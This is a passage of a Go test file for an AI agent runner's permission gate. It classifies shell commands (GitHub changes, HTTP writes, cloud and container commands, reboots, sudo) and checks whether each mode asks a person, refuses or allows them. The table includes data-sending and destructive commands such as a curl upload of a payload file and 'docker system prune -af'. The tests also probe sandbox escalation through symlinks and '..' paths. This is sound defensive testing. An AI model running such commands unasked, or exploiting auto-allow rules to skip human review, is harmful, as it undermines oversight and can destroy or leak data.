		"gh pr create --fill":                                     "a GitHub change",
		"gh api repos/a/b/issues -f title=x":                      "a GitHub change",
		"gh pr view 12 --json state":                              "",
		"gh api -X POST repos/a/b/dispatches":                     "a GitHub change",
		"curl -d @payload.json https://example.com/hook":          "an HTTP write",
		"kubectl apply -f deploy.yaml":                            "a cluster or cloud change",
		"aws s3 cp out s3://bucket/out":                           "a cluster or cloud change",
		"aws ec2 terminate-instances --instance-ids i-1":          "a cluster or cloud change",
		"kubectl get pods -o wide":                                "",
		"aws s3 ls s3://bucket":                                   "",
		"systemctl restart orbit-runner-root.service":             "a service change",
		"systemctl list-units --type=service | grep orbit":        "",
		"sudo ls /root":                                           "a privilege change",
		"grep -n sudo setup.sh":                                   "",
		"if true; then reboot; fi":                                "a power change",
		"grep -n shutdown runner.log":                             "",
		"npm publish --access public":                             "a publish",
		"docker push registry/image:tag":                          "a publish",
		"docker run --rm -v $PWD:/w swift:6.1 swift test":         "a container command",
		"docker pull alpine:latest":                               "a container command",
		"docker -H unix:///var/run/docker.sock pull alpine":       "a container command",
		"docker --context prod exec -it web sh":                   "a container command",
		"cd /w && docker build -t x .":                            "a container command",
		"docker compose -f stack.yml up -d":                       "a container command",
		"docker-compose down -v":                                  "a container command",
		"podman run --rm alpine true":                             "a container command",
		"nerdctl pull alpine":                                     "a container command",
		"docker image rm alpine":                                  "a container command",
		"docker system prune -af":                                 "a container command",
		"docker ps -a":                                            "",
		"docker images --format '{{.Repository}}'":                "",
		"docker inspect web | jq .":                               "",
		"docker logs --tail 50 web":                               "",
		"docker compose -f up.yml ps":                             "",
		"grep -n 'docker pull' Makefile":                          "",
		"go test ./... && git status --short":                     "",
	} {
		if got := dshToolGateMatch(command); got != want {
			t.Errorf("dshToolGateMatch(%q) = %q, want %q", command, got, want)
		}
	}
	for _, rule := range dshToolGateRules {
		if strings.Contains(rule.Pattern, "(?=") || strings.Contains(rule.Pattern, "(?!") || strings.Contains(rule.Pattern, "(?<") || strings.Contains(rule.Pattern, "(?i") {
			t.Errorf("%s: the plugin compiles these in JavaScript too; no lookarounds or inline flags", rule.Name)
		}
	}
}

// TestDshContainerGateByMode: docker pull and docker run act through the daemon's socket and write no file, so
// Default's and Don't Ask's read-only sandbox never stops them (acceptance test 35G1i087, 2026-12-17). The tool
// gate asks before each, and the runner answers that ask for the mode: a card in Default, a refusal without a
// card in Don't Ask, an allow without a card in Auto.
func TestDshContainerGateByMode(t *testing.T) {
	for _, command := range []string{"docker pull alpine:latest", "docker run --rm alpine:latest true"} {
		if got := dshToolGateMatch(command); got != "a container command" {
			t.Fatalf("dshToolGateMatch(%q) = %q: the gate plugin would not ask", command, got)
		}
		for _, tc := range []struct{ mode, want, note string }{
			{"default", "card", ""},
			{"dontAsk", dshRejectOnce, "permission_denied"},
			{"auto", dshAllowOnce, "permission_auto_allowed"},
		} {
			t.Run(tc.mode+"/"+command, func(t *testing.T) {
				policy, err := dshPermissionPolicyFor(tc.mode)
				if err != nil {
					t.Fatal(err)
				}
				p, b := newDshBridgeProbe(policy)
				// The gate's ask carries the shell call as dsh made it: no escalation.
				p.calls["call-docker"] = dshPermissionAsk{TurnID: "t1", ToolCallID: "call-docker", Name: "bash",
					Input: map[string]interface{}{"command": command, "description": "container"}}
				b.workspace = "/w"
				b.begin()
				b.request("perm-1", dshPermissionParams("call-docker"))
				if tc.want == "card" {
					asked := <-p.asked
					if mapValue(asked.Input)["command"] != command {
						t.Fatalf("the card must show the command: %+v", asked)
					}
					p.answer <- dshRejectOnce
					if replies := p.waitReplies(t, 1); outcomeOf(replies[0]) != dshRejectOnce {
						t.Fatalf("replies = %+v", replies)
					}
					b.wait()
					return
				}
				replies := p.waitReplies(t, 1)
				events := p.events.snapshot()
				if outcomeOf(replies[0]) != tc.want || len(p.asked) != 0 || len(events) != 1 || events[0].payload["subtype"] != tc.note {
					t.Fatalf("%s must answer %s without a card: replies=%+v events=%+v", tc.mode, tc.want, replies, events)
				}
			})
		}
	}
}

// TestDshRealContainerGateAsksInDefault, ...RefusesInDontAsk and ...AllowsInAuto: the pinned dsh runs docker pull
// and docker run through its own shell tool, with a docker on PATH that reports every call it gets to a local
// sink (it writes no file, as the real one does not). Default files a card for each and nothing runs while it is
// open or after it is refused; Don't Ask refuses each without a card; Auto runs each without a card. docker ps,
// a read, runs unasked in every mode.
func TestDshRealContainerGateAsksInDefault(t *testing.T) { dshRealContainerGateScenario(t, "default") }

func TestDshRealContainerGateRefusesInDontAsk(t *testing.T) {
	dshRealContainerGateScenario(t, "dontAsk")
}

func TestDshRealContainerGateAllowsInAuto(t *testing.T) { dshRealContainerGateScenario(t, "auto") }

func dshRealContainerGateScenario(t *testing.T, mode string) {
	var mu sync.Mutex
	var calls []string
	sink := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		mu.Lock()
		calls = append(calls, strings.TrimPrefix(r.URL.Path, "/docker/"))
		mu.Unlock()
		w.WriteHeader(http.StatusNoContent)
	}))
	defer sink.Close()
	seen := func() []string {
		mu.Lock()
		defer mu.Unlock()
		return append([]string(nil), calls...)
	}
	h := newDshRealHarness(t, mode, true)
	curl, err := exec.LookPath("curl")
	if err != nil {
		t.Skip("the fake docker reports through curl")
	}
	// In the workspace, which every mode's sandbox shows (Auto's hides the rest of /tmp), and the only directory
	// on the command's PATH: a fake the sandbox cannot see fails as "not found", never as the machine's docker.
	bin := filepath.Join(h.work, ".fake-docker")
	if err := os.MkdirAll(bin, 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(bin, "docker"), []byte("#!/bin/sh\nexec "+curl+" -sS -o /dev/null "+sink.URL+"/docker/\"$1\"\n"), 0o755); err != nil {
		t.Fatal(err)
	}
	on := "PATH=" + bin + " "
	pull, run, ps := on+"docker pull alpine:latest && echo pulled", on+"docker run --rm alpine:latest true && echo ran", on+"docker ps && echo listed"
	h.model.plans = []dshPlan{
		{tool: "bash", args: map[string]interface{}{"command": pull, "description": "pull"}},
		{tool: "bash", args: map[string]interface{}{"command": run, "description": "run"}},
		{tool: "bash", args: map[string]interface{}{"command": ps, "description": "list"}},
		{text: "P4 container gate answer"},
	}
	h.start()
	h.send("t1", "message", "Pull, run, then list.")
	cards := 0
	if mode == "default" {
		for i, command := range []string{pull, run} {
			card := h.waitCard(i + 1)
			if got := firstString(mapValue(card.Body["input"]), "command"); got != command {
				t.Fatalf("card %d shows %q, want %q", i+1, got, command)
			}
			// The card stays open a while: nothing may run before a person answers.
			time.Sleep(500 * time.Millisecond)
			if got := seen(); len(got) != 0 {
				t.Fatalf("docker ran while card %d was unanswered: %v", i+1, got)
			}
			h.cp.decide(card.ID, "DENIED")
			cards++
		}
	}
	done := h.settled("t1")
	want := map[string][]string{"default": {"ps"}, "dontAsk": {"ps"}, "auto": {"pull", "run", "ps"}}[mode]
	got := seen()
	if done.Status != stSucceeded || !reflect.DeepEqual(got, want) || len(h.cp.cards()) != cards ||
		(mode == "dontAsk" && len(h.notes("permission_denied")) != 2) ||
		(mode == "auto" && len(h.notes("permission_auto_allowed")) != 2) {
		t.Fatalf("turn = %+v docker calls=%v want %v cards=%d denied=%+v allowed=%+v", done, got, want, len(h.cp.cards()),
			h.notes("permission_denied"), h.notes("permission_auto_allowed"))
	}
	h.end()
	h.evidence(t.Name(), map[string]interface{}{"mode": mode, "dockerCalls": got, "cards": cards})
}

// TestDshRealToolGateAsksInAuto: the file sandbox confines writes, not the network, so Orbit's tool
// gate asks before a command that acts on another system, and the runner answers the ask for the
// mode. Auto allows it without a card, as Claude Code's Auto runs any command (2026-12-16): the HTTP
// write is sent, and an ordinary command runs unasked as before.
func TestDshRealToolGateAsksInAuto(t *testing.T) { dshRealToolGateScenario(t, "auto") }

// TestDshRealToolGateRefusesInDontAsk: the same HTTP write is refused in Don't Ask, without a card.
func TestDshRealToolGateRefusesInDontAsk(t *testing.T) { dshRealToolGateScenario(t, "dontAsk") }

func dshRealToolGateScenario(t *testing.T, mode string) {
	var mu sync.Mutex
	var posted []string
	sink := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		body, _ := io.ReadAll(r.Body)
		mu.Lock()
		posted = append(posted, string(body))
		mu.Unlock()
		w.WriteHeader(http.StatusNoContent)
	}))
	defer sink.Close()
	h := newDshRealHarness(t, mode, true)
	post := "curl -sS -X POST --data-binary P4-gate " + sink.URL + "/upload && echo posted"
	h.model.plans = []dshPlan{
		{tool: "bash", args: map[string]interface{}{"command": post, "description": "post"}},
		{tool: "bash", args: map[string]interface{}{"command": "printf ordinary", "description": "print"}},
		{text: "P4 gate answer"},
	}
	h.start()
	h.send("t1", "message", "Post, then print.")
	done := h.settled("t1")
	uses, results := h.tools("t1")
	ordinary := ""
	for id, use := range uses {
		if mapValue(use["input"])["command"] == "printf ordinary" {
			ordinary = firstString(results[id], "content")
		}
	}
	mu.Lock()
	sent := len(posted)
	mu.Unlock()
	wantCards, wantSent := 0, map[string]int{"auto": 1, "dontAsk": 0}[mode]
	if done.Status != stSucceeded || sent != wantSent || ordinary != "ordinary" || len(h.cp.cards()) != wantCards ||
		(mode == "dontAsk" && len(h.notes("permission_denied")) != 1) ||
		(mode == "auto" && len(h.notes("permission_auto_allowed")) != 1) {
		t.Fatalf("turn = %+v posted=%d ordinary=%q cards=%d notes=%+v", done, sent, ordinary, len(h.cp.cards()), h.notes("permission_denied"))
	}
	h.end()
	h.evidence(t.Name(), map[string]interface{}{"mode": mode, "posted": sent, "cards": wantCards, "ordinaryRanUnasked": true})
}

// TestDshAutoUploadsEdit: Auto lets dsh's own write and edit tools escalate into the session's uploads directory
// without a card, as a Claude Code session writes there (--add-dir); anywhere else, a link out of it, a call that
// asks for no escalation and every other tool still go to a person.
func TestDshAutoUploadsEdit(t *testing.T) {
	work, uploads, outside := t.TempDir(), t.TempDir(), t.TempDir()
	if err := os.Symlink(outside, filepath.Join(uploads, "out")); err != nil {
		t.Fatal(err)
	}
	ask := func(name, path string, escalated bool) dshPermissionAsk {
		input := map[string]interface{}{"file_path": path}
		if escalated {
			input["sandbox_permissions"], input["justification"] = "danger-full-access", "bench"
		}
		return dshPermissionAsk{Name: name, Input: input}
	}
	for _, tc := range []struct {
		name string
		ask  dshPermissionAsk
		want bool
	}{
		{"write in uploads", ask("write", filepath.Join(uploads, "bench", "_check.py"), true), true},
		{"edit in uploads", ask("edit", filepath.Join(uploads, "a.txt"), true), true},
		{"relative path leaving the workspace", ask("write", filepath.Join("..", filepath.Base(uploads), "a.txt"), true), filepath.Dir(work) == filepath.Dir(uploads)},
		{"outside", ask("write", filepath.Join(outside, "a.txt"), true), false},
		{"link out of uploads", ask("write", filepath.Join(uploads, "out", "a.txt"), true), false},
		{"dot-dot out of uploads", ask("write", filepath.Join(uploads, "..", filepath.Base(outside), "a.txt"), true), false},
		{"not escalated", ask("write", filepath.Join(uploads, "a.txt"), false), false},
		{"other tool", ask("bash", filepath.Join(uploads, "a.txt"), true), false},
	} {
		t.Run(tc.name, func(t *testing.T) {
			if got := dshAutoUploadsEdit(tc.ask, work, uploads); got != tc.want {
				t.Fatalf("dshAutoUploadsEdit = %v, want %v", got, tc.want)
			}
		})
	}
	if dshAutoUploadsEdit(ask("write", filepath.Join(uploads, "a.txt"), true), work, "") {
		t.Fatal("without an uploads directory nothing is allowed")
	}
	// A routine command may write the uploads directory too, once it is named as a root (paths outside the temp
	// areas, which are roots already).
	cp := dshPermissionAsk{Name: "bash", Input: map[string]interface{}{"command": "cp a.txt /srv/uploads/s1/a.txt",
		"sandbox_permissions": "danger-full-access", "justification": "bench"}}
	if dshEscalatedCommandRoutine(cp, "/w") || !dshEscalatedCommandRoutine(cp, "/w", "/srv/uploads/s1") {
		t.Fatal("a command writing the uploads directory is routine only with that directory as a root")
	}
}

// dshEscalatedCommandRoutine is Auto's routine classifier (routineShellCommandAllowed, which Pi's Auto reads) on
// the command a dsh escalation carries, in the directory it names.
func dshEscalatedCommandRoutine(ask dshPermissionAsk, workspace string, extraRoots ...string) bool {
	input := mapValue(ask.Input)
	return routineShellCommandAllowed(firstString(input, "command"), firstString(input, "workdir"), workspace, extraRoots...)
}
